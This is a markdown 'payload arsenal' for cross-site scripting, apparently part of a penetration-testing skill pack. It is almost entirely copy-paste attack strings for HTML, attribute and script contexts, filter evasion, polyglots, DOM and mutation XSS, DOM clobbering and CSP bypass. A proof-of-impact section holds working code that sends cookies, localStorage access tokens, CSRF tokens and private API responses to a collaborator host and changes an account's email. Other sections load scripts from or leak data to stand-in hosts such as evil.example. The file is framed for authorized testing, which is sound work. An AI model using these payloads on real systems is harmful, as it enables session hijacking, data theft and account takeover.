# XSS Payload Arsenal — `godmode-xss`

Exhaustive, copy-paste payload set. Authorized testing only. Pick by **context** (where your input lands) and **defense** (sanitizer / CSP / WAF). `SKILL.md` carries the curated subset and methodology — this file is the long tail. Every block notes when/why it works. Confirm execution to a collaborator you control; never exfiltrate real users' data.

Legend: `<id>` = your OAST/collaborator subdomain; `document.domain` used as a benign proof instead of destructive actions.

---

## 1. Canaries & context discovery

```text
gm0x"'<>`{{7*7}}        # greppable; reveals encoding + context + CSTI in one shot
gm0x</script>           # does the app break out of a script block?
gm0x"onmouseover="      # attribute-context probe
"><img src=x id=gm0x>   # tag-breakout probe
```

How it reflects decides the breakout:
- verbatim in HTML text → inject a tag
- inside `value="..."` → break the attribute / add a handler
- inside `<script>...'gm0x'...` → break the JS string/statement
- HTML-encoded (`&lt;`) → not HTML-context; pivot to attribute/JS/DOM or sanitizer bypass
- `{{7*7}}`→`49` server-side → SSTI (`godmode-ssti`); client-side → CSTI (below)

---

## 2. HTML text context

```html
<svg onload=alert(document.domain)>
<img src=x onerror=alert(document.domain)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<details open ontoggle=alert(1)>
<video><source onerror=alert(1)>
<audio src/onerror=alert(1)>
<marquee onstart=alert(1)>
<style onload=alert(1)></style>                 <!-- some browsers/parsers -->
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<keygen autofocus onfocus=alert(1)>             <!-- legacy -->
<iframe src=javascript:alert(1)>
<iframe srcdoc="&lt;svg onload=alert(1)&gt;"></iframe>
<object data=javascript:alert(1)>                <!-- historical: unreliable in current browsers -->
<embed src=javascript:alert(1)>                  <!-- historical: plugin-era vector -->
<form><button formaction=javascript:alert(1)>X   <!-- click-required -->
<math><maction actiontype=statusline xlink:href=javascript:alert(1)>X</maction></math>
```

## 3. Attribute context breakouts

```html
<!-- quoted attribute: break out with a matching quote + > -->
"><svg onload=alert(1)>
'><svg onload=alert(1)>
<!-- quote blocked or stripped but you stay in-tag: add a handler -->
" autofocus onfocus=alert(1) x="
" onmouseover=alert(1) x="
" onpointerover=alert(1) x="        <!-- pointer events -->
<!-- unquoted attribute: a space ends the attribute -->
x onerror=alert(1) src=y
<!-- inside an existing event handler (double context) -->
';alert(1)//        ');alert(1)//
<!-- inside src/href already (URL context) -->
javascript:alert(1)
```

## 4. JavaScript string / script context

```html
<!-- string context: close the quote, run, comment the tail -->
'-alert(document.domain)-'
";alert(document.domain)//
'};alert(1);{'                        <!-- break an object/block -->
</script><svg onload=alert(1)>        <!-- break the whole block -->
<!-- template-literal context -->
${alert(1)}
`-alert(1)-`
<!-- inside a JS comment -->
*/alert(1)/*
<!-- JSON reflected into a <script> block (common SPA bootstrap) -->
</script><script>alert(1)</script>
```

## 5. No-parentheses / no-spaces / no-quotes

```html
<svg onload=alert`1`>                 <!-- tagged template = no parens -->
<svg onload=alert&lpar;1&rpar;>       <!-- entity parens in attribute -->
<svg/onload=alert(1)>                 <!-- slash instead of space -->
<img/src/onerror=alert(1)>
<svg%0aonload=alert(1)>               <!-- newline as separator -->
<svg	onload=alert(1)>               <!-- tab as separator -->
<svg onload=location=/javascript:alert(1)/.source>   <!-- no quotes: regex .source -->
<svg onload=eval(atob`YWxlcnQoMSk`)>  <!-- base64 payload, no quotes -->
```

## 6. Name-building (keyword `alert`/`eval` filtered)

```html
<svg onload="window['al'+'ert'](document.domain)">
<img src=x onerror="top[/al/.source+/ert/.source](1)">
<svg onload="self['ale'+'rt'](1)">
<svg onload="(alert)(1)">             <!-- wrap to beat anchored regex -->
<svg onload="[].constructor.constructor('alert(1)')()">  <!-- Function constructor -->
<svg onload="setTimeout('aler'+'t(1)')">
<svg onload="Function('ale'+'rt(1)')()">
```

## 7. Polyglots (fire across many contexts)

```text
# Ultimate polyglot (Gareth Heyes / 0xsobky style)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
# Compact attribute+tag polyglot
"'><img src=x onerror=alert(document.domain)>
# Script-string + tag-break
'};alert(1);//</script><svg onload=alert(1)>
```

## 8. DOM XSS — sources → sinks

```js
// Common sinks fed by common sources
element.innerHTML = location.hash.slice(1)              // #<img src=x onerror=alert(1)>
document.write(location.search)                         // ?x=<script>alert(1)</script>
eval(location.hash.slice(1))                            // #alert(1)
setTimeout(location.hash.slice(1))                      // #alert(1)
new Function(userInput)()                               // alert(1)
el.setAttribute('href', userInput)                      // javascript:alert(1)
jQuery(location.hash)                                   // #<img src=x onerror=alert(1)>  (old jQuery $() runs HTML)
$('#x').html(userInput)
```

```js
// postMessage sink with missing/loose origin check — exploit page you control:
<iframe src="https://target/page"></iframe>
<script>frames[0].postMessage('<img src=x onerror=alert(document.domain)>','*')</script>
// window.name (survives navigation, invisible to server)
window.name='<img src=x onerror=alert(1)>'; location='https://target/sink'
```

Stealthiest DOM sources (no server-side evidence): `location.hash`, `window.name`, `postMessage`, `localStorage`.

## 9. Mutation XSS (mXSS) — defeat sanitizers

mXSS works because the browser's parser **re-serializes and mutates** markup *after* the sanitizer approved it; inert input becomes a live sink. All version-specific — fingerprint the sanitizer and test against the target build.

```html
<!-- foreign content / namespace confusion (SVG/MathML flip parsing on reserialization) -->
<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>
<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
<!-- raw-text element (<style>/<xmp>/<noembed>) moved into a foreign context reparses -->
<svg><style>&lt;a href=&quot;&gt;&lt;img src=x onerror=alert(1)&gt;
<!-- template-streaming / processing-instruction route (HyperText Mischief Language, 2025):
     a <template> whose content is streamed into a PI-marked location; a raw-text <style>
     reparses once relocated into MathML/SVG. Exact payload is engine/build-specific — read
     the PortSwigger write-up and test against the target sanitizer version. -->
<!-- comment-based (older DOMPurify) -->
<!--><script>alert(1)</script>-->
```

Fingerprint: `DOMPurify.version` in console, or bundle/source-map strings. Map to a CVE: `2024-47875`/`2024-45801` (nesting), `2025-26791` (`SAFE_FOR_TEMPLATES` `${}`), MathML/SVG namespace confusion. Reporting fix = "upgrade to current".

## 10. Framework sinks (modern SPA)

```text
# React — JSX text auto-escapes. Sinks:
dangerouslySetInnerHTML={{__html: userInput}}
href={userInput}  /  src={userInput}           # "javascript:" URIs
ref callback writing innerHTML; third-party HTML widgets

# Angular — modern Angular escapes interpolation. Sinks:
[innerHTML]="userInput"                         # bypassed only via bypassSecurityTrustHtml
bypassSecurityTrustHtml / TrustResourceUrl / Url / Script / Style
# CSTI (older/misused): {{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}               # AngularJS 1.x
# AngularJS sandbox-escape chains are version-pinned; confirm the version.

# Vue — mustache {{ }} escapes. Sinks:
v-html="userInput"
:href="userInput"  (javascript:)                # dynamic binding
# Vue2 CSTI: {{_c.constructor('alert(1)')()}}  (template/expression contexts)
# Vue3 removed many gadgets; focus on v-html and dynamic :href/:src.

# Svelte — {@html userInput} is the raw sink.
# Next.js — dangerouslySetInnerHTML in RSC/pages; Image/Link href props.
# htmx — hx-* attributes + server HTML injection; unsanitized OOB swaps.
# Markdown renderers (marked/markdown-it) — raw HTML passthrough, autolink javascript:
```

Rule: in a modern SPA, text interpolation is safe; the bug is a **raw-HTML sink** or a **URL binding** accepting `javascript:`/`data:`.

## 11. DOM clobbering (HTML-only injection, no script/handlers)

```html
<!-- clobber a global the app's own JS reads -->
<a id=x href="javascript:alert(1)">              <!-- window.x -->
<a id="CONFIG"><a id="CONFIG" name="url" href="//evil/x.js">   <!-- window.CONFIG.url -->
<form id=x><input name=attributes></form>        <!-- nested property via DOM collections -->
<iframe name=self></iframe>                       <!-- clobber window.self in some code -->
<img name=body>                                   <!-- document.body in legacy code -->
<!-- clobber the loader/nonce config → bridge to CSP bypass -->
<a id=cfg><a id=cfg name=scriptSrc href="//evil/evil.js">
```

Use DOM Invader / the DOMino tooling to auto-discover clobbering gadgets in reused client libraries.

## 12. CSP-bypass gadgets (what runs after you inject)

```html
<!-- JSONP on an allowlisted host -->
<script src="https://allowed.cdn/jsonp?callback=alert(document.domain)//"></script>
<!-- Angular/library host on allowlist + unsafe-eval → CSTI gadget -->
<div ng-app>{{constructor.constructor('alert(1)')()}}</div>
<!-- missing base-uri → relative script hijack -->
<base href="//evil.example/">
<!-- missing object-src: plugin-era route (Flash ended 2020). A data: document in <object> runs in an
     opaque origin, not the target's, so it does not prove XSS. Keep for legacy targets only. -->
<object data="data:text/html,<script>alert(1)</script>"></object>
<!-- reused nonce on a cached page: copy it from the raw response (nonce attributes are hidden from DOM/CSS) -->
<script nonce="REUSED_NONCE">alert(document.domain)</script>
<!-- form-action missing (does not fall back to default-src) -> scriptless form exfil -->
<form action="//<id>.oast.site/f"><button>Continue</button><textarea name=x>
<!-- strict-dynamic: inject into an already-trusted script's input so trust propagates -->
<!-- nonce reuse/predictability: copy the live nonce into your injected <script nonce=...> -->
```

Full CSP decision matrix in `bypasses.md`.

## 13. Proving impact (Safe PoC — your canary only)

```js
// Session/cookie theft (non-HttpOnly only)
new Image().src='//<id>.oast.site/c?'+encodeURIComponent(document.cookie);
// Token theft from SPA storage (JWT in localStorage)
fetch('//<id>.oast.site/t?'+encodeURIComponent(localStorage.getItem('access_token')));
// Anti-CSRF token exfil to enable a privileged action
fetch('//<id>.oast.site/csrf?'+document.querySelector('[name=csrf]').value);
// Read-only proof that you can read what the victim sees: page title + a fixed marker, no user input captured
new Image().src='//<id>.oast.site/v?t='+encodeURIComponent(document.title)+'&m=gm0x';
// Account takeover demo: change email on YOUR second account
fetch('/api/account/email',{method:'POST',credentials:'include',
  headers:{'content-type':'application/json'},
  body:JSON.stringify({email:'attacker+canary@yourdomain.test'})});
// Fetch & exfil same-origin secret page (SPA API as the victim)
fetch('/api/me',{credentials:'include'}).then(r=>r.text()).then(t=>
  navigator.sendBeacon('//<id>.oast.site/x',t));
// Origin proof for the report: show the injected code runs in the target origin, then stop
console.log('xss-proof', document.domain, location.pathname, Date.now());
```

Do not capture keystrokes or install service workers or other persistence on a target, even as a demo: they
collect real input or outlive the test. Describe that impact in the report instead.

## 14. Dangling-markup exfil (scripting fully blocked by CSP)

```html
<!-- swallow page markup up to the next quote into a request to you.
     Chrome blocks resource URLs containing both a raw newline and "<" (PortSwigger Academy, dangling markup),
     so this only works in Chrome when the swallowed text has no such pair; test per browser. -->
<img src='//evil.example/log?x=
<!-- when img-src is blocked, use a form/anchor that submits on interaction -->
<form action='//evil.example/log'><input name=x value='
<a href='//evil.example/log?x='>click</a>
<!-- CSS-based exfil of attribute values (attribute selectors + background url) -->
<style>input[value^=a]{background:url(//evil/a)}</style>
<!-- nested-selector chunking used against login-link tokens (Heyes, "CSS: the bomb inside your inbox", 2026-08) -->
<style>a[href^="https://target.example/login?token="]{&[href*="en=00000"]{background:url(//<id>.oast.site/?s=00000)}}</style>
```

## 15. Quiet confirmation (OPSEC)

```js
new Image().src='//<id>.oast.site/x?c='+encodeURIComponent(document.domain) // no popup
print()      // blocked-alert environments
```
